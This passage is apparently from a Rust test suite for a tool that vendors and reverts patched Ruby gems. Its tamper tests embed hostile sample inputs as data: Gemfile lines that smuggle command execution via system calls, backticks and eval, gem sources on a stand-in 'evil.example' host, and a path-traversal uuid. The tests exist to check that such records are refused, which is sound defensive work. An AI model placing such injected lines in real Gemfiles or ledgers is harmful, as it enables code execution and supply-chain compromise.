            run_vendor_service(&root, &blobs, &installed, &record, &cfg).await,
        );
        assert!(
            error.contains("prebuilt") || error.contains("service"),
            "{error}"
        );
    }
    /// `service` mode + a terminal miss (`not_found`) hard-fails naming the
    /// unavailability (the `auto` fallback leg is covered above).
    #[tokio::test]
    async fn service_unavailable_service_mode_refuses() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let server = wiremock::MockServer::start().await;
        mount_gem_status(&server, "not_found").await;
        let cfg = gem_service_cfg(&server.uri(), VendorSource::Service, false);

        let (code, detail) =
            unwrap_refused(run_vendor_service(&root, &blobs, &installed, &record, &cfg).await);
        assert_eq!(code, "vendor_prebuilt_unavailable");
        assert!(detail.contains("unavailable"), "{detail}");
        assert!(!root.join(".socket").exists());
    }

    /// `service` mode + a stub-artifact GET failure (HTTP 500) hard-fails
    /// with the "could not fetch the stub gemspec" detail.
    #[tokio::test]
    async fn stub_fetch_failure_service_mode_refuses() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let gem = make_gem(&[("lib/rack.rb", PATCHED)]);
        let sri = sri_sha512(&gem);
        let stub_sri = sri_sha512(SERVICE_STUB);
        let server = wiremock::MockServer::start().await;
        mount_gem_granted_stub_get_fails(&server, &gem, &sri, &stub_sri).await;
        let cfg = gem_service_cfg(&server.uri(), VendorSource::Service, false);

        let (code, detail) =
            unwrap_refused(run_vendor_service(&root, &blobs, &installed, &record, &cfg).await);
        assert_eq!(code, "vendor_prebuilt_required");
        assert!(
            detail.contains("could not fetch the stub gemspec"),
            "{detail}"
        );
        assert!(!root.join(format!(".socket/vendor/gem/{UUID}")).exists());
    }

    /// `auto` + the same stub-fetch failure warns (`vendor_prebuilt_unavailable`)
    /// and builds locally with the local stub.
    #[tokio::test]
    async fn stub_fetch_failure_auto_warns_and_builds_locally() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let gem = make_gem(&[("lib/rack.rb", PATCHED)]);
        let sri = sri_sha512(&gem);
        let stub_sri = sri_sha512(SERVICE_STUB);
        let server = wiremock::MockServer::start().await;
        mount_gem_granted_stub_get_fails(&server, &gem, &sri, &stub_sri).await;
        let cfg = gem_service_cfg(&server.uri(), VendorSource::Service, false);

        let error = crate::vendor::test_support::expect_failure(
            run_vendor_service(&root, &blobs, &installed, &record, &cfg).await,
        );
        assert!(
            error.contains("prebuilt") || error.contains("service"),
            "{error}"
        );
    }
    /// `service` mode + a served `.gem` whose extracted layout misses the
    /// recorded file paths fails closed (`vendor_prebuilt_layout_mismatch`
    /// miss → `vendor_prebuilt_required` refusal); no husk is left.
    #[tokio::test]
    async fn service_layout_mismatch_service_mode_refuses() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let gem = make_gem(&[("wrong/rack.rb", PATCHED)]);
        let sri = sri_sha512(&gem);
        let stub_sri = sri_sha512(SERVICE_STUB);
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &gem, &sri, Some((SERVICE_STUB, &stub_sri))).await;
        let cfg = gem_service_cfg(&server.uri(), VendorSource::Service, false);

        let (code, detail) =
            unwrap_refused(run_vendor_service(&root, &blobs, &installed, &record, &cfg).await);
        assert_eq!(code, "vendor_prebuilt_required");
        assert!(detail.contains("unexpected layout"), "{detail}");
        assert!(!root.join(format!(".socket/vendor/gem/{UUID}")).exists());
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
    }

    /// The gemspec a gem ships under its own name, as bundler's template
    /// writes one. A patch that fixes a gem's file permissions names it,
    /// like every other file the gem ships.
    const SHIPPED_GEMSPEC: &[u8] = b"Gem::Specification.new do |spec|\n  spec.name = \"rack\"\n  spec.files = `git ls-files -z`.split(\"\\x0\")\nend\n";

    /// `record`, also naming the gem's own `rack.gemspec` with the content
    /// `shipped` and a mode, as a patch of the gem's file permissions does.
    fn naming_own_gemspec(mut record: PatchRecord, shipped: &[u8]) -> PatchRecord {
        let hash = compute_git_sha256_from_bytes(shipped);
        record.files.insert(
            "rack.gemspec".to_string(),
            PatchFileInfo {
                before_hash: hash.clone(),
                after_hash: hash,
                mode: crate::manifest::schema::FileMode::parse("0644"),
            },
        );
        record
    }

    /// A patch that names the gem's own `<name>.gemspec` vendors: the served
    /// gem is held to every file of the patch, and the copy then carries the
    /// stub at that path. A second run finds the copy in sync, and the copy
    /// verifies by its other patched files and its inventory.
    #[tokio::test]
    async fn a_patch_naming_the_gems_own_gemspec_vendors_with_the_stub() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let record = naming_own_gemspec(record, SHIPPED_GEMSPEC);
        let gem = make_gem(&[("lib/rack.rb", PATCHED), ("rack.gemspec", SHIPPED_GEMSPEC)]);
        let (sri, stub_sri) = (sri_sha512(&gem), sri_sha512(SERVICE_STUB));
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &gem, &sri, Some((SERVICE_STUB, &stub_sri))).await;
        let cfg = gem_service_cfg(&server.uri(), VendorSource::Service, false);

        let (result, entry, _) =
            unwrap_done(run_vendor_service(&root, &blobs, &installed, &record, &cfg).await);
        assert!(result.success, "{:?}", result.error);
        assert_eq!(
            tokio::fs::read(copy_gemspec(&root)).await.unwrap(),
            SERVICE_STUB,
            "the copy carries the stub, not the gemspec the gem ships"
        );
        let entry = entry.expect("a ledger entry");
        crate::vendor::test_support::persist(&root, PURL, entry.clone()).await;

        // In sync: nothing is asked of the service and nothing is rebuilt.
        let asked = crate::vendor::test_support::request_count(&server).await;
        let (again, rebuilt, warnings) =
            unwrap_done(run_vendor_service(&root, &blobs, &installed, &record, &cfg).await);
        assert!(again.success, "{:?}", again.error);
        assert!(rebuilt.is_none(), "no new ledger entry");
        assert!(warnings.is_empty(), "{warnings:?}");
        assert_eq!(
            crate::vendor::test_support::request_count(&server).await,
            asked
        );

        let verify = || crate::vendor::verify::verify_vendored_patch_record(&root, &entry, &record);
        assert_eq!(verify().await, Ok(()));
        // The stub's bytes are the inventory's to vouch for.
        tokio::fs::write(copy_gemspec(&root), b"tampered\n")
            .await
            .unwrap();
        assert_eq!(verify().await, Err("vendor_inventory_mismatch".to_string()));
        tokio::fs::write(copy_gemspec(&root), SERVICE_STUB)
            .await
            .unwrap();
        // Every other file of the patch is still held to its hash.
        tokio::fs::write(copy_lib(&root), PRISTINE).await.unwrap();
        assert_eq!(verify().await, Err("vendor_hash_mismatch".to_string()));
    }

    /// The exemption is of the stub's path alone, and only for the copy:
    /// a served gem whose own `<name>.gemspec` is not the one the patch
    /// names is refused like any other file that is not the patched one.
    #[tokio::test]
    async fn a_served_gem_whose_own_gemspec_is_not_the_patched_one_is_refused() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let record = naming_own_gemspec(record, SHIPPED_GEMSPEC);
        let gem = make_gem(&[("lib/rack.rb", PATCHED), ("rack.gemspec", b"other\n")]);
        let (sri, stub_sri) = (sri_sha512(&gem), sri_sha512(SERVICE_STUB));
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &gem, &sri, Some((SERVICE_STUB, &stub_sri))).await;
        let cfg = gem_service_cfg(&server.uri(), VendorSource::Service, false);

        let (code, detail) =
            unwrap_refused(run_vendor_service(&root, &blobs, &installed, &record, &cfg).await);
        assert_eq!(code, "vendor_prebuilt_required");
        assert!(detail.contains("unexpected layout"), "{detail}");
        assert!(!root.join(format!(".socket/vendor/gem/{UUID}")).exists());
    }

    /// A patch that names nothing but the gem's own `<name>.gemspec` leaves
    /// no file of the copy to hash: without an inventory nothing vouches
    /// for the copy, and it is not attested. A gemspec of the same name
    /// below the root is no stub and stays held to its hash.
    #[tokio::test]
    async fn a_copy_with_only_its_stub_to_show_is_not_attested() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let full = naming_own_gemspec(record.clone(), SHIPPED_GEMSPEC);
        let gem = make_gem(&[("lib/rack.rb", PATCHED), ("rack.gemspec", SHIPPED_GEMSPEC)]);
        let (sri, stub_sri) = (sri_sha512(&gem), sri_sha512(SERVICE_STUB));
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &gem, &sri, Some((SERVICE_STUB, &stub_sri))).await;
        let cfg = gem_service_cfg(&server.uri(), VendorSource::Service, false);
        let (result, entry, _) =
            unwrap_done(run_vendor_service(&root, &blobs, &installed, &full, &cfg).await);
        assert!(result.success, "{:?}", result.error);
        let entry = entry.expect("a ledger entry");

        let mut only_stub = full.clone();
        only_stub.files.retain(|file, _| file == "rack.gemspec");
        let verify = crate::vendor::verify::verify_vendored_patch_record;
        assert_eq!(verify(&root, &entry, &only_stub).await, Ok(()));
        let mut unrecorded = entry.clone();
        unrecorded.artifact.file_inventory = None;
        assert_eq!(
            verify(&root, &unrecorded, &only_stub).await,
            Err("no_files".to_string())
        );

        let mut nested = record.clone();
        let stub = full.files["rack.gemspec"].clone();
        nested.files.insert("spec/rack.gemspec".to_string(), stub);
        assert_eq!(
            verify(&root, &unrecorded, &nested).await,
            Err("file_not_found".to_string())
        );
        // Nor does a name that is no plain gem token leave a file out.
        assert_eq!(files_beside_stub(&nested.files, "spec/rack").len(), 2);
        assert_eq!(files_beside_stub(&nested.files, "rack").len(), 2);
        assert_eq!(files_beside_stub(&full.files, "rack").len(), 1);
    }

    /// A re-run over a copy whose patch names nothing but the gem's own
    /// `<name>.gemspec` has no patched file to hash: the copy is in sync
    /// while it matches the ledger's inventory, and is rebuilt when a file
    /// of it changed or the ledger has no inventory.
    #[tokio::test]
    async fn a_rerun_holds_a_copy_with_only_its_stub_to_the_inventory() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let mut record = naming_own_gemspec(record, SHIPPED_GEMSPEC);
        record.files.retain(|file, _| file == "rack.gemspec");
        let gem = make_gem(&[("lib/rack.rb", PATCHED), ("rack.gemspec", SHIPPED_GEMSPEC)]);
        let (sri, stub_sri) = (sri_sha512(&gem), sri_sha512(SERVICE_STUB));
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &gem, &sri, Some((SERVICE_STUB, &stub_sri))).await;
        let cfg = gem_service_cfg(&server.uri(), VendorSource::Service, false);
        let rerun = || run_vendor_service(&root, &blobs, &installed, &record, &cfg);
        let rebuilt = |warnings: &[VendorWarning]| {
            warnings.iter().any(|w| w.code == "vendor_artifact_rebuilt")
        };

        let (result, entry, _) = unwrap_done(rerun().await);
        assert!(result.success, "{:?}", result.error);
        let entry = entry.expect("a ledger entry");
        assert!(entry.artifact.file_inventory.is_some());

        // No ledger entry yet: nothing vouches for the copy.
        let (_, _, warnings) = unwrap_done(rerun().await);
        assert!(rebuilt(&warnings), "{warnings:?}");

        crate::vendor::test_support::persist(&root, PURL, entry).await;
        let (_, again, warnings) = unwrap_done(rerun().await);
        assert!(again.is_none() && warnings.is_empty(), "{warnings:?}");

        tokio::fs::write(copy_lib(&root), PRISTINE).await.unwrap();
        let (_, _, warnings) = unwrap_done(rerun().await);
        assert!(rebuilt(&warnings), "{warnings:?}");
        assert_eq!(tokio::fs::read(copy_lib(&root)).await.unwrap(), PATCHED);
    }

    /// `auto` + the same layout mismatch warns and falls back to the local
    /// build — the wrong-layout service bytes never land in the copy.
    #[tokio::test]
    async fn service_layout_mismatch_auto_falls_back_with_warning() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let gem = make_gem(&[("wrong/rack.rb", PATCHED)]);
        let sri = sri_sha512(&gem);
        let stub_sri = sri_sha512(SERVICE_STUB);
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &gem, &sri, Some((SERVICE_STUB, &stub_sri))).await;
        let cfg = gem_service_cfg(&server.uri(), VendorSource::Service, false);

        let error = crate::vendor::test_support::expect_failure(
            run_vendor_service(&root, &blobs, &installed, &record, &cfg).await,
        );
        assert!(
            error.contains("prebuilt") || error.contains("service"),
            "{error}"
        );
    }
    /// A served `.gem` whose data.tar.gz carries a DIRECTORY at the stub
    /// path (`rack.gemspec/…`) makes the stub write fail — a hard
    /// `vendor_prebuilt_write_failed`, no husk.
    #[tokio::test]
    async fn service_gem_with_dir_at_stub_path_hard_fails() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let gem = make_gem(&[("lib/rack.rb", PATCHED), ("rack.gemspec/inner.rb", b"x")]);
        let sri = sri_sha512(&gem);
        let stub_sri = sri_sha512(SERVICE_STUB);
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &gem, &sri, Some((SERVICE_STUB, &stub_sri))).await;
        let cfg = gem_service_cfg(&server.uri(), VendorSource::Service, false);

        let (code, detail) =
            unwrap_refused(run_vendor_service(&root, &blobs, &installed, &record, &cfg).await);
        assert_eq!(code, "vendor_prebuilt_write_failed");
        assert!(detail.contains("cannot write the stub gemspec"), "{detail}");
        assert!(!root.join(format!(".socket/vendor/gem/{UUID}")).exists());
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
    }

    /// A regular FILE squatting `.socket/vendor/gem` makes the service
    /// stage's `create_dir_all` fail — a hard `vendor_prebuilt_write_failed`
    /// naming the un-creatable path; the pair is untouched.
    #[tokio::test]
    async fn service_stage_create_failure_hard_fails() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        tokio::fs::create_dir_all(root.join(".socket/vendor"))
            .await
            .unwrap();
        tokio::fs::write(root.join(".socket/vendor/gem"), b"not a dir")
            .await
            .unwrap();
        let gem = make_gem(&[("lib/rack.rb", PATCHED)]);
        let sri = sri_sha512(&gem);
        let stub_sri = sri_sha512(SERVICE_STUB);
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &gem, &sri, Some((SERVICE_STUB, &stub_sri))).await;
        let cfg = gem_service_cfg(&server.uri(), VendorSource::Service, false);

        let (code, detail) =
            unwrap_refused(run_vendor_service(&root, &blobs, &installed, &record, &cfg).await);
        assert_eq!(code, "vendor_prebuilt_write_failed");
        assert!(detail.contains("cannot create"), "{detail}");
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_DIRECT
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
    }

    /// An invalid served stub that DOES assign `licenses` must not carry the
    /// "also omits `licenses`" advisory — the empty-note branch of the
    /// invalid-stub refusal detail.
    #[tokio::test]
    async fn invalid_stub_with_licenses_omits_licenses_advisory() {
        const STUB_INVALID_WITH_LICENSE: &[u8] = b"# -*- encoding: utf-8 -*-\n# stub: rack 3.2.6 ruby lib\n\nGem::Specification.new do |s|\n  s.name = \"rack\".freeze\n  s.version = \"3.2.6\".freeze\n  s.licenses = [\"MIT\".freeze]\n  s.require_paths = [\"lib\".freeze]\nend\n";
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let gem = make_gem(&[("lib/rack.rb", PATCHED)]);
        let sri = sri_sha512(&gem);
        let stub_sri = sri_sha512(STUB_INVALID_WITH_LICENSE);
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(
            &server,
            &gem,
            &sri,
            Some((STUB_INVALID_WITH_LICENSE, &stub_sri)),
        )
        .await;
        let cfg = gem_service_cfg(&server.uri(), VendorSource::Service, false);

        let (code, detail) =
            unwrap_refused(run_vendor_service(&root, &blobs, &installed, &record, &cfg).await);
        assert_eq!(code, "vendor_prebuilt_stub_invalid");
        assert!(detail.contains("does not assign"), "{detail}");
        assert!(
            !detail.contains("also omits"),
            "a stub assigning licenses must not get the licenses advisory: {detail}"
        );
        assert!(!root.join(".socket").exists());
    }

    #[tokio::test]
    async fn invalid_served_and_local_stub_refuses_with_honest_note() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        tokio::fs::write(
            installed
                .parent()
                .unwrap()
                .parent()
                .unwrap()
                .join("specifications/rack-3.2.6.gemspec"),
            "Gem::Specification.new do |s|\n  s.name = \"rack\"\n  s.version = \"3.2.6\"\nend\n",
        )
        .await
        .unwrap();
        let gem = make_gem(&[("lib/rack.rb", PATCHED)]);
        let sri = sri_sha512(&gem);
        let stub_sri = sri_sha512(SERVICE_STUB_INVALID);
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &gem, &sri, Some((SERVICE_STUB_INVALID, &stub_sri))).await;
        let cfg = gem_service_cfg(&server.uri(), VendorSource::Service, false);

        let (code, detail) =
            unwrap_refused(run_vendor_service(&root, &blobs, &installed, &record, &cfg).await);
        assert_eq!(code, "vendor_prebuilt_stub_invalid");
        assert!(
            detail.contains("Retry after the patch service publishes a corrected artifact"),
            "the served-stub defect must ride the local refusal: {detail}"
        );
        assert!(!root.join(".socket").exists());
    }

    // ── revert guard / drift / failure legs (coverage-gap) ────────────────

    /// SECURITY: a traversal uuid in a (tamperable) ledger entry must refuse
    /// the revert before any disk access — wiring and artifact untouched.
    #[tokio::test]
    async fn revert_refuses_traversal_uuid() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (r1, e1, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        let mut entry = e1.unwrap();
        entry.uuid = "../../escape".to_string();
        let gemfile_wired = tokio::fs::read(root.join(GEMFILE)).await.unwrap();
        let lock_wired = tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap();

        let outcome = revert_gem(&entry, &root, false).await;
        assert!(!outcome.success);
        assert!(
            outcome
                .error
                .as_deref()
                .unwrap_or("")
                .contains("non-canonical patch uuid"),
            "{:?}",
            outcome.error
        );
        assert_eq!(
            tokio::fs::read(root.join(GEMFILE)).await.unwrap(),
            gemfile_wired,
            "refusal happens before any wiring restore"
        );
        assert_eq!(
            tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap(),
            lock_wired
        );
        assert!(
            root.join(copy_rel()).join("lib/rack.rb").is_file(),
            "artifact untouched"
        );
    }

    /// An unrecognized wiring kind (a newer ledger) warns and continues —
    /// forward compatibility: the known records still restore byte-exactly.
    /// The unknown record is a left-alone fragment, so the copy dir it may
    /// still reference is kept (the family-wide drift-keep), never deleted
    /// under a record this build cannot read.
    #[tokio::test]
    async fn revert_unrecognized_wiring_kind_warns_and_continues() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (r1, e1, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        let mut entry = e1.unwrap();
        entry.wiring.push(WiringRecord {
            file: GEMFILE_LOCK.to_string(),
            kind: "gemfile_lock_future_thing".to_string(),
            action: WiringAction::Added,
            key: Some("rack".to_string()),
            original: None,
            new: None,
        });

        let outcome = revert_gem(&entry, &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        let unknown: Vec<_> = outcome
            .warnings
            .iter()
            .filter(|w| w.detail.contains("unrecognized wiring kind"))
            .collect();
        assert_eq!(unknown.len(), 1, "{:?}", outcome.warnings);
        assert_eq!(unknown[0].code, "vendor_lock_entry_drifted");
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_DIRECT,
            "known records still restore"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
        assert!(
            outcome.kept_artifact && root.join(format!(".socket/vendor/gem/{UUID}")).exists(),
            "an unreadable record keeps the copy dir it may reference"
        );
    }

    /// Artifact removal failing at revert's END (read-only parent dir): the
    /// wiring is ALREADY restored (it runs first) and the outcome reports
    /// the removal failure instead of a false success.
    #[cfg(unix)]
    #[tokio::test]
    async fn revert_artifact_removal_failure_reports_error_after_restore() {
        use std::os::unix::fs::PermissionsExt;
        if unsafe { libc::geteuid() } == 0 {
            return; // root ignores mode bits — the trigger cannot fire
        }
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (r1, e1, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        let entry = e1.unwrap();

        let eco = root.join(".socket/vendor/gem");
        tokio::fs::set_permissions(&eco, std::fs::Permissions::from_mode(0o555))
            .await
            .unwrap();
        let outcome = revert_gem(&entry, &root, false).await;
        tokio::fs::set_permissions(&eco, std::fs::Permissions::from_mode(0o755))
            .await
            .unwrap();

        assert!(!outcome.success, "{outcome:?}");
        assert!(
            outcome
                .error
                .as_deref()
                .unwrap_or("")
                .contains("failed to remove"),
            "{:?}",
            outcome.error
        );
        assert!(
            root.join(format!(".socket/vendor/gem/{UUID}")).exists(),
            "the un-removable uuid dir is still there"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_DIRECT,
            "wiring restored before the removal attempt"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
    }

    /// A deleted Gemfile is reported as missing (NotFound → nothing can
    /// route through the copy via it, so NOT a drift-keep) while the lock
    /// record still restores and the artifact is still removed.
    #[tokio::test]
    async fn revert_missing_gemfile_warns_and_restores_lock() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (r1, e1, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        let entry = e1.unwrap();
        tokio::fs::remove_file(root.join(GEMFILE)).await.unwrap();

        let outcome = revert_gem(&entry, &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        assert!(!outcome.drift_skipped(), "{:?}", outcome.warnings);
        let missing = outcome
            .warnings
            .iter()
            .filter(|w| w.code == "vendor_lockfile_missing")
            .count();
        assert_eq!(missing, 1, "{:?}", outcome.warnings);
        assert!(!root.join(GEMFILE).exists(), "the missing file stays gone");
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
        assert!(!root.join(format!(".socket/vendor/gem/{UUID}")).exists());
    }

    /// A deleted lock reports BOTH lock-side records (spec + checksum, via
    /// NotFound) as missing — not drift — while the Gemfile still restores
    /// and the artifact is still removed.
    #[tokio::test]
    async fn revert_missing_lock_warns_and_restores_gemfile() {
        let (_tmp, root, installed, blobs, record) =
            fixture_318(SPIKE_GEMFILE_CHECKSUMS, SPIKE_LOCK_CHECKSUMS_BEFORE).await;
        let (r1, e1, _) =
            unwrap_done(run_vendor_318(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        let entry = e1.unwrap();
        assert_eq!(entry.wiring.len(), 3);
        tokio::fs::remove_file(root.join(GEMFILE_LOCK))
            .await
            .unwrap();

        let outcome = revert_gem(&entry, &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        assert!(!outcome.drift_skipped(), "{:?}", outcome.warnings);
        let missing = outcome
            .warnings
            .iter()
            .filter(|w| w.code == "vendor_lockfile_missing")
            .count();
        assert_eq!(
            missing, 2,
            "both lock-side records report the missing lock: {:?}",
            outcome.warnings
        );
        assert!(!root.join(GEMFILE_LOCK).exists());
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            SPIKE_GEMFILE_CHECKSUMS
        );
        assert!(!root.join(format!(".socket/vendor/gem/{UUID}")).exists());
    }

    /// The ledger is committed, so a record can say anything. A record
    /// whose text is not the pair edit of THIS gem — Ruby put back into the
    /// Gemfile, a line of the Gemfile that vendoring did not write, lock
    /// lines beyond the gem's own — fails the revert, and neither file is
    /// written.
    #[tokio::test]
    async fn revert_refuses_records_that_are_not_this_gems_pair_edit() {
        fn gemfile_original(e: &mut VendorEntry, line: &str) {
            e.wiring[0].original = Some(Value::String(line.to_string()));
        }
        type Tamper = Box<dyn Fn(&mut VendorEntry)>;
        let ruby = |line: &'static str| -> Tamper { Box::new(move |e| gemfile_original(e, line)) };
        let cases: Vec<(&str, Tamper)> = vec![
            (
                "a method call",
                ruby("gem \"rack\", system(\"touch PWNED\").to_s"),
            ),
            ("a backtick", ruby("gem \"rack\", `touch PWNED`")),
            (
                "an interpolation",
                ruby("gem \"rack\", \"#{`touch PWNED`}\""),
            ),
            (
                "a second statement",
                ruby("gem \"rack\"; system(\"touch PWNED\")"),
            ),
            (
                "a second line",
                ruby("gem \"rack\"\nsystem(\"touch PWNED\")"),
            ),
            (
                "another source",
                ruby("gem \"rack\", git: \"https://evil.example/rack.git\""),
            ),
            (
                "a source in a hash",
                ruby("gem \"rack\", { git: \"https://evil.example/rack.git\" }"),
            ),
            (
                "an option the vendored line does not carry",
                ruby("gem \"rack\", \"~> 3.1\", require: \"evil\""),
            ),
            ("another gem", ruby("gem \"evil\"")),
            ("an indented declaration", ruby("  gem \"rack\"")),
            ("no declaration", ruby("eval(File.read(\"x\"))")),
            (
                "a Gemfile line vendoring did not write",
                Box::new(|e| {
                    e.wiring[0].new = Some(Value::String("gem \"puma\"".to_string()));
                    gemfile_original(e, "gem \"puma\"; system(\"touch PWNED\")");
                }),
            ),
            (
                "a lock section beyond the spec block",
                Box::new(|e| {
                    let lines = e.wiring[1]
                        .original
                        .as_mut()
                        .unwrap()
                        .as_array_mut()
                        .unwrap();
                    lines[0] = Value::String(
                        "    rack (3.2.6)\n\nGIT\n  remote: https://evil.example/rack.git".into(),
                    );
                }),
            ),
            (
                "another gem's spec line",
                Box::new(|e| {
                    let lines = e.wiring[1]
                        .original
                        .as_mut()
                        .unwrap()
                        .as_array_mut()
                        .unwrap();
                    lines.insert(1, Value::String("    evil (6.6.6)".into()));
                }),
            ),
            (
                "another gem's dependency entry",
                Box::new(|e| {
                    let lines = e.wiring[1]
                        .original
                        .as_mut()
                        .unwrap()
                        .as_array_mut()
                        .unwrap();
                    lines.push(Value::String("  evil".into()));
                }),
            ),
        ];
        for (label, tamper) in cases {
            let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
            let (result, entry, _) =
                unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
            assert!(result.success, "{label}: {:?}", result.error);
            let mut entry = entry.unwrap();
            tamper(&mut entry);
            let wired = (
                tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                    .await
                    .unwrap(),
            );

            for dry_run in [true, false] {
                let outcome = revert_gem(&entry, &root, dry_run).await;
                assert!(!outcome.success, "{label}");
                let error = outcome.error.unwrap_or_default();
                assert!(error.contains("ledger record"), "{label}: {error}");
                assert!(!outcome.kept_artifact, "{label}");
            }
            let after = (
                tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                    .await
                    .unwrap(),
            );
            assert_eq!(after, wired, "{label}: neither file is written");
            assert!(root.join(copy_rel()).exists(), "{label}: the copy stays");
        }
    }

    /// A record the revert would refuse to write is not in the way once the
    /// pre-vendor declaration is back by hand: nothing is left to write
    /// for it, so the lock still follows.
    #[tokio::test]
    async fn revert_converges_once_a_refused_declaration_is_restored_by_hand() {
        // What a ledger written before the rewrite refused computed
        // arguments can hold.
        let computed = "gem \"rack\", rack_version_for(:prod)";
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (_, entry, _) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        let mut entry = entry.unwrap();
        entry.wiring[0].original = Some(Value::String(computed.to_string()));
        assert!(!revert_gem(&entry, &root, false).await.success);

        let by_hand = GEMFILE_DIRECT.replace("gem \"rack\", \"~> 3.1\"", computed);
        tokio::fs::write(root.join(GEMFILE), &by_hand)
            .await
            .unwrap();
        let outcome = revert_gem(&entry, &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            by_hand
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
        assert!(!root.join(copy_rel()).exists());
    }

    /// The rewrite drops the positional arguments and the revert puts them
    /// back from the ledger, so a declaration whose positional argument is
    /// computed is refused up front: nothing is vendored that could not be
    /// reverted.
    #[tokio::test]
    async fn computed_positional_arguments_are_refused_before_anything_is_written() {
        for declaration in [
            "gem \"rack\", rack_version_for(:prod)",
            "gem \"rack\", File.read(\"RACK_VERSION\").strip",
            "gem \"rack\", \"~> #{version_for(:rack)}\"",
        ] {
            let gemfile = GEMFILE_DIRECT.replace("gem \"rack\", \"~> 3.1\"", declaration);
            let (_tmp, root, installed, blobs, record) = fixture(&gemfile, LOCK_DIRECT).await;
            let (code, detail) =
                unwrap_refused(run_vendor(&root, &blobs, &installed, &record, false).await);
            assert_eq!(
                code, "gemfile_declaration_not_editable",
                "{declaration}: {detail}"
            );
            assert!(
                detail.contains("computes a positional argument"),
                "{declaration}: {detail}"
            );
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                gemfile
            );
